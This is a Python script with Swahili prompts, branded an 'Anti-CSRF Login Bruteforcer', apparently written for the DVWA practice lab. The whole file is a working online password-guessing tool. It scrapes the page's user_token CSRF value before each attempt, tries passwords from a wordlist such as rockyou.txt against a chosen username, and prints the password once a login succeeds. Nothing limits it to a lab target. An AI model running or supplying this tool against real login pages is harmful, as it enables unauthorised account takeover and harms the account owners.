import os
import sys
import requests
from bs4 import BeautifulSoup


BANNER = """
███╗   ███╗██████╗ ███████╗██╗   ██╗███████╗████████╗███████╗███╗   ███╗████████╗███████╗
████╗ ████║██╔══██╗██╔════╝╚██╗ ██╔╝██╔════╝╚══██╔══╝██╔════╝████╗ ████║╚══██╔══╝╚══███╔╝
██╔████╔██║██████╔╝███████╗ ╚████╔╝ ███████╗   ██║   █████╗  ██╔████╔██║   ██║     ███╔╝ 
██║╚██╔╝██║██╔══██╗╚════██║  ╚██╔╝  ╚════██║   ██║   ██╔══╝  ██║╚██╔╝██║   ██║    ███╔╝  
██║ ╚═╝ ██║██║  ██║███████║   ██║   ███████║   ██║   ███████╗██║ ╚═╝ ██║   ██║   ███████╗
╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝   ╚═╝   ╚══════╝   ╚═╝   ╚══════╝╚═╝     ╚═╝   ╚═╝   ╚══════╝
                                                                                         
               [ ANTI-CSRF LOGIN BRUTEFORCER v1.0 ]
               FOUNDER & CEO: MRSYSTEM_TZ
========================================================================================
"""

print(BANNER)


LOGIN_URL = input("[?] Weka URL ya ukurasa wa Login (mfano: http://localhost/dvwa/login.php): ").strip()
if not LOGIN_URL:
    print("[-] Hitilafu: URL haiwezi kuwa wazi!")
    sys.exit(1)


USERNAME = input("[?] Weka Username ya target (mfano: admin): ").strip()
if not USERNAME:
    USERNAME = "admin"


WORDLIST_PATH = input("[?] Weka njia ya Wordlist (mfano: /usr/share/wordlists/rockyou.txt): ").strip()

if not os.path.exists(WORDLIST_PATH):
    print(f"[-] Hitilafu: Faili halipatikani kwenye njia uliyoweka: {WORDLIST_PATH}")
    sys.exit(1)

print("\n[*] Kila kitu kiko sawa. Mtambo unaandaa muunganisho...")
print("-" * 88)

session = requests.Session()

try:
    with open(WORDLIST_PATH, 'r', encoding='utf-8', errors='ignore') as file:
        counter = 0
        for line in file:
            password = line.strip()
            
            if not password:
                continue
                
            counter += 1
            
            try:
                response = session.get(LOGIN_URL, timeout=5)
                soup = BeautifulSoup(response.text, 'html.parser')
                
                token_element = soup.find('input', {'name': 'user_token'})
                
                if not token_element:
                    print("\n[-] Hitilafu: 'user_token' haikupatikana kwenye HTML ya ukurasa huu.")
                    sys.exit(1)
                    
                user_token = token_element['value']
                
                payload = {
                    'username': USERNAME,
                    'password': password,
                    'Login': 'Login',
                    'user_token': user_token
                }
                
                login_response = session.post(LOGIN_URL, data=payload, timeout=5)
                
                if "Login failed" not in login_response.text and login_response.status_code == 200:
                    print(f"\n[+] SUCCESS!!! Password Imepatikana baada ya majaribio {counter}!")
                    print(f"[+] Username: {USERNAME}")
                    print(f"[+] Password: {password}")
                    print("========================================================================================")
                    break
                else:
                    print(f"[{counter}] Jaribio: {password:<15} | Token: {user_token[:10]}... | FAILED")
                    
            except requests.exceptions.RequestException as e:
                print(f"\n[-] Hitilafu ya mtandao kwenye jaribio la {counter}: {e}")
                continue

except KeyboardInterrupt:
    print("\n[-] Shambulio limesitishwa na mtumiaji (Ctrl+C).")
    sys.exit(0)

print("\n[*] Zoezi limekamilika.")
